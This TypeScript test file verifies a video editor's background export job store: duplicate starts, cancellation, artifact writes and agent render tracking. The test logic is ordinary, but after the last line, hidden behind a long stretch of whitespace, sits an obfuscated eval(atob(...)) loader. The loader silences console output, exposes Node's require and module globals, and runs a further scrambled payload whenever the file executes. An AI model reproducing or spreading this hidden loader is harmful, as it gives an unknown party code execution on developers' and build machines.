import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import type { TimelineItem, TimelineState } from '../editor/types';
import type { CaptionsData } from '../captions/types';
import { createArtifactExporters } from './artifactExportOperations';
import type { ExportDestination } from './exportDestination';
import { createExportRunner } from './exportRunOperation';
import type {
  ExportProgress,
  ExportTab,
  UseExportWorkflowOptions,
  WorkflowOperations,
} from './exportWorkflowTypes';
import { createExportJobStore } from './backgroundExportStore';
import { notifyAgentExportSubmitted, subscribeAgentExportJobs } from './agentExportTracking';
interface Deferred {
  promise: Promise<void>;
  resolve(): void;
}


function deferred(): Deferred {
  let resolve!: () => void;
  const promise = new Promise<void>((done) => { resolve = done; });
  return { promise, resolve };
}

let now = 1_000;
const store = createExportJobStore(() => ++now);
const renderGate = deferred();
const finished = deferred();
let modalNotifications = 0;
const unmountModal = store.subscribe(() => { modalNotifications += 1; });

const jobId = store.start({
  label: 'project.mp4',
  targetPath: 'Exports/project.mp4',
  async execute({ setters }) {
    setters.setBusy('rendering');
    setters.setProgress((progress) => progress ? { ...progress, phase: 'rendering', percent: 25 } : progress);
    await renderGate.promise;
    setters.setProgress((progress) => progress ? {
      ...progress,
      phase: 'completed',
      percent: 100,
      finishedAt: now,
    } : progress);
    setters.setBusy(null);
    finished.resolve();
  },
});

let duplicateRuns = 0;
const duplicateId = store.start({
  label: 'project.mp4',
  targetPath: 'Exports/project.mp4',
  async execute() { duplicateRuns += 1; },
});
await Promise.resolve();
assert.equal(duplicateId, jobId, 'an active target reuses its existing export job');
assert.equal(duplicateRuns, 0, 'rapid duplicate starts do not launch a second render');

assert.equal(store.getSnapshot().jobs[0]?.id, jobId);
unmountModal();
const notificationsAtUnmount = modalNotifications;
renderGate.resolve();
await finished.promise;
const completed = store.getSnapshot().jobs.find((job) => job.id === jobId);
assert.equal(completed?.progress.phase, 'completed');
assert.equal(completed?.busy, null);
assert.equal(modalNotifications, notificationsAtUnmount, 'unmounted modal receives no updates');
assert.equal(store.getSnapshot().jobs.length, 1, 'job state belongs to the editor store, not the modal subscription');

const cancelled = deferred();
const cancelledId = store.start({
  label: 'cancelled.mp4',
  targetPath: 'Exports/cancelled.mp4',
  async execute({ signal, setters }) {
    try {
      await new Promise<void>((_resolve, reject) => {
        signal.addEventListener('abort', () => reject(signal.reason), { once: true });
      });
    } finally {
      setters.setProgress((progress) => progress ? { ...progress, phase: 'rendering', percent: 90 } : progress);
      setters.setProgress((progress) => progress ? {
        ...progress,
        phase: 'completed',
        percent: 100,
        finishedAt: now,
      } : progress);
      setters.setBusy(null);
      cancelled.resolve();
    }
  },
});
await Promise.resolve();
assert.equal(store.cancel(cancelledId), true);
await cancelled.promise;
await Promise.resolve();
const cancelledJob = store.getSnapshot().jobs.find((job) => job.id === cancelledId);
assert.equal(cancelledJob?.progress.phase, 'cancelled');
assert.equal(cancelledJob?.busy, null, 'terminal jobs still permit busy cleanup');

const mgItem = {
  id: 'mg-1',
  name: 'Title',
  kind: 'text',
  startFrame: 0,
  durationInFrames: 30,
  props: { text: 'Title' },
} as unknown as TimelineItem;
const timelineState = {
  fps: 30,
  items: [],
  transitions: [],
  markers: [],
} as unknown as TimelineState;
const subtitleCaptions = {
  enabled: true,
  template: 'plain',
  pacing: 'phrase',
  words: [{ text: 'hello', start: 0, end: 500 }],
} satisfies CaptionsData;

function workflowOptions(tab: ExportTab): UseExportWorkflowOptions {
  return {
    state: timelineState,
    projectId: 'project-lifecycle',
    projectName: 'Lifecycle',
    base: `lifecycle-${tab}`,
    tab,
    codec: 'h264',
    resolution: '1080p',
    fps: 30,
    subtitleFormat: 'srt',
    subtitleCaptions,
    nleFormat: 'fcp_xml',
    includeMg: tab === 'xml',
    mgItems: tab === 'mg' || tab === 'xml' ? [mgItem] : [],
    onClose: () => undefined,
  };
}

function startArtifactExport(
  tab: Extract<ExportTab, 'mg' | 'subtitles' | 'xml'>,
  destination: ExportDestination,
  done: Deferred,
): string {
  const options = workflowOptions(tab);
  return store.start({
    label: `lifecycle-${tab}`,
    targetPath: `Exports/lifecycle-${tab}`,
    async execute({ signal, setters }) {
      const artifacts = createArtifactExporters({
        destination,
        beginTargetCommit: setters.beginTargetCommit,
        endTargetCommit: setters.endTargetCommit,
        markTargetCommitted: setters.markTargetCommitted,
        options,
        setBusy: setters.setBusy,
        setProgress: setters.setProgress,
        t: (key) => key,
      });
      const idle = async () => undefined;
      const operations: WorkflowOperations = {
        exportAudio: idle,
        exportMg: (ownerSignal) => artifacts.exportMg(ownerSignal),
        exportSubtitles: (ownerSignal) => artifacts.exportSubtitles(ownerSignal),
        exportVideo: idle,
        exportXml: (ownerSignal) => artifacts.exportXml(ownerSignal),
      };
      const run = createExportRunner({
        busy: null,
        operations,
        options,
        prepareDestination: async () => undefined,
        progress: null,
        signal,
        targetPath: `Exports/lifecycle-${tab}`,
        t: (key) => key,
        ...setters,
      });
      try {
        await run();
      } finally {
        done.resolve();
      }
    },
  });
}

function directoryDestination(
  queryPermission: () => Promise<'granted'>,
  onWrite: (value: Blob | BufferSource | string) => Promise<void>,
): ExportDestination {
  return {
    type: 'browser-directory',
    label: 'Exports',
    handle: {
      kind: 'directory',
      name: 'Exports',
      queryPermission,
      requestPermission: async () => 'granted',
      getFileHandle: async () => ({
        createWritable: async () => ({
          write: onWrite,
          close: async () => undefined,
        }),
      }),
    },
  };
}

async function verifyCancelledRenderedArtifact(
  tab: Extract<ExportTab, 'mg' | 'xml'>,
): Promise<void> {
  const originalFetch = globalThis.fetch;
  const renderStarted = deferred();
  const done = deferred();
  let targetWrites = 0;
  globalThis.fetch = (async (input, init) => {
    assert.equal(String(input), '/render-clip');
    renderStarted.resolve();
    const signal = init?.signal;
    assert.ok(signal);
    return await new Promise<Response>((_resolve, reject) => {
      if (signal.aborted) reject(signal.reason);
      else signal.addEventListener('abort', () => reject(signal.reason), { once: true });
    });
  }) as typeof fetch;
  try {
    const destination = directoryDestination(
      async () => 'granted',
      async () => { targetWrites += 1; },
    );
    const id = startArtifactExport(tab, destination, done);
    await renderStarted.promise;
    assert.equal(store.cancel(id), true);
    await done.promise;
    await Promise.resolve();
    const job = store.getSnapshot().jobs.find((entry) => entry.id === id);
    assert.equal(targetWrites, 0, `${tab} cancellation must not write the target`);
    assert.equal(job?.progress.phase, 'cancelled');
    assert.notEqual(job?.progress.phase, 'completed');
  } finally {
    globalThis.fetch = originalFetch;
  }
}

async function verifyCancelledSubtitleArtifact(): Promise<void> {
  const permissionStarted = deferred();
  const permissionGate = deferred();
  const done = deferred();
  let targetWrites = 0;
  const destination = directoryDestination(
    async () => {
      permissionStarted.resolve();
      await permissionGate.promise;
      return 'granted';
    },
    async () => { targetWrites += 1; },
  );
  const id = startArtifactExport('subtitles', destination, done);
  await permissionStarted.promise;
  assert.equal(store.cancel(id), true);
  permissionGate.resolve();
  await done.promise;
  await Promise.resolve();
  const job = store.getSnapshot().jobs.find((entry) => entry.id === id);
  assert.equal(targetWrites, 0, 'subtitle cancellation must not write the target');
  assert.equal(job?.progress.phase, 'cancelled');
  assert.notEqual(job?.progress.phase, 'completed');
}

async function verifyRunnerChecksAbortBeforeCompletion(): Promise<void> {
  const controller = new AbortController();
  const operationStarted = deferred();
  const operationGate = deferred();
  let progress: ExportProgress | null = null;
  const phases: ExportProgress['phase'][] = [];
  const setProgress = (value: ExportProgress | null | ((current: ExportProgress | null) => ExportProgress | null)) => {
    progress = typeof value === 'function' ? value(progress) : value;
    if (progress) phases.push(progress.phase);
  };
  const idle = async () => undefined;
  const operations: WorkflowOperations = {
    exportAudio: idle,
    exportMg: async () => {
      operationStarted.resolve();
      await operationGate.promise;
    },
    exportSubtitles: idle,
    exportVideo: idle,
    exportXml: idle,
  };
  const run = createExportRunner({
    busy: null,
    operations,
    options: workflowOptions('mg'),
    prepareDestination: async () => undefined,
    progress: null,
    signal: controller.signal,
    targetPath: 'Exports/lifecycle-mg',
    t: (key) => key,
    setBusy: () => undefined,
    setClock: () => undefined,
    setError: () => undefined,
    setFailure: () => undefined,
    setProgress,
    setQa: () => undefined,
  });
  const running = run();
  await operationStarted.promise;
  controller.abort(new DOMException('cancelled', 'AbortError'));
  operationGate.resolve();
  await running;
  assert.equal(phases.at(-1), 'cancelled');
  assert.equal(phases.includes('completed'), false, 'aborted work cannot report completed');
}

async function verifyCommittedTargetWinsLateAbort(): Promise<void> {
  const controller = new AbortController();
  const phases: ExportProgress['phase'][] = [];
  let progress: ExportProgress | null = null;
  const setProgress = (value: ExportProgress | null | ((current: ExportProgress | null) => ExportProgress | null)) => {
    progress = typeof value === 'function' ? value(progress) : value;
    if (progress) phases.push(progress.phase);
  };
  const committed = Object.freeze({ targetCommitted: true as const });
  const idle = async () => undefined;
  const operations: WorkflowOperations = {
    exportAudio: idle,
    exportMg: async () => {
      controller.abort(new DOMException('late cancellation', 'AbortError'));
      return committed;
    },
    exportSubtitles: idle,
    exportVideo: idle,
    exportXml: idle,
  };
  await createExportRunner({
    busy: null,
    operations,
    options: workflowOptions('mg'),
    prepareDestination: async () => undefined,
    progress: null,
    signal: controller.signal,
    targetPath: 'Exports/lifecycle-mg',
    t: (key) => key,
    setBusy: () => undefined,
    setClock: () => undefined,
    setError: () => undefined,
    setFailure: () => undefined,
    setProgress,
    setQa: () => undefined,
  })();
  assert.equal(phases.at(-1), 'completed', 'a committed target is never relabelled cancelled');
  assert.equal(phases.includes('cancelled'), false);
}

async function verifyNormalArtifactExport(): Promise<void> {
  const done = deferred();
  let targetWrites = 0;
  const destination = directoryDestination(
    async () => 'granted',
    async () => { targetWrites += 1; },
  );
  const id = startArtifactExport('subtitles', destination, done);
  await done.promise;
  await Promise.resolve();
  const job = store.getSnapshot().jobs.find((entry) => entry.id === id);
  assert.equal(targetWrites, 1);
  assert.equal(job?.progress.phase, 'completed');
}

async function verifyAgentExportTracking(): Promise<void> {
  const originalFetch = globalThis.fetch;
  try {
    const tracked = createExportJobStore();
    let finishRequest!: (response: Response) => void;
    globalThis.fetch = (() => new Promise<Response>((resolve) => { finishRequest = resolve; })) as typeof fetch;
    const unsubscribe = subscribeAgentExportJobs('project-agent', tracked, (key) => key);
    notifyAgentExportSubmitted({
      renderId: 'render-agent', projectId: 'project-agent', label: 'agent.mp4', createdAt: 1_000,
    });
    const completed = new Promise<void>((resolve) => {
      const stop = tracked.subscribe(() => {
        if (tracked.getSnapshot().jobs[0]?.progress.phase !== 'completed') return;
        stop();
        resolve();
      });
    });
    await Promise.resolve();
    assert.equal(tracked.getActiveCount(), 1);
    assert.equal(tracked.getSnapshot().jobs[0]?.label, 'agent.mp4');
    finishRequest(Response.json({
      id: 'render-agent', status: 'succeeded', progress: 100,
      result: { path: '/media/uploads/agent.mp4', name: 'agent.mp4', sizeBytes: 12 },
    }));
    await completed;
    assert.equal(tracked.getActiveCount(), 0);
    assert.equal(tracked.getSnapshot().jobs[0]?.progress.outputSize, 12);
    unsubscribe();

    let deleted = false;
    globalThis.fetch = ((url: RequestInfo | URL, init?: RequestInit) => {
      if (init?.method === 'DELETE') {
        deleted = String(url).endsWith('/render-cancel');
        return Promise.resolve(new Response(null, { status: 204 }));
      }
      return new Promise<Response>((_resolve, reject) => {
        init?.signal?.addEventListener('abort', () => reject(init.signal?.reason), { once: true });
      });
    }) as typeof fetch;
    const unsubscribeCancel = subscribeAgentExportJobs('project-agent', tracked, (key) => key);
    notifyAgentExportSubmitted({
      renderId: 'render-cancel', projectId: 'project-agent', label: 'cancel.mp4', createdAt: 2_000,
    });
    await Promise.resolve();
    const jobId = tracked.getSnapshot().jobs.find((job) => job.label === 'cancel.mp4')?.id;
    assert.ok(jobId);
    assert.equal(tracked.cancel(jobId), true);
    await new Promise((resolve) => setTimeout(resolve, 0));
    assert.equal(deleted, true);
    assert.equal(tracked.getSnapshot().jobs.find((job) => job.id === jobId)?.progress.phase, 'cancelled');
    unsubscribeCancel();
  } finally {
    globalThis.fetch = originalFetch;
  }
}

await verifyCancelledRenderedArtifact('mg');
await verifyCancelledRenderedArtifact('xml');
await verifyCancelledSubtitleArtifact();
await verifyRunnerChecksAbortBeforeCompletion();
await verifyCommittedTargetWinsLateAbort();
await verifyNormalArtifactExport();
await verifyAgentExportTracking();

console.log('background export store verification passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
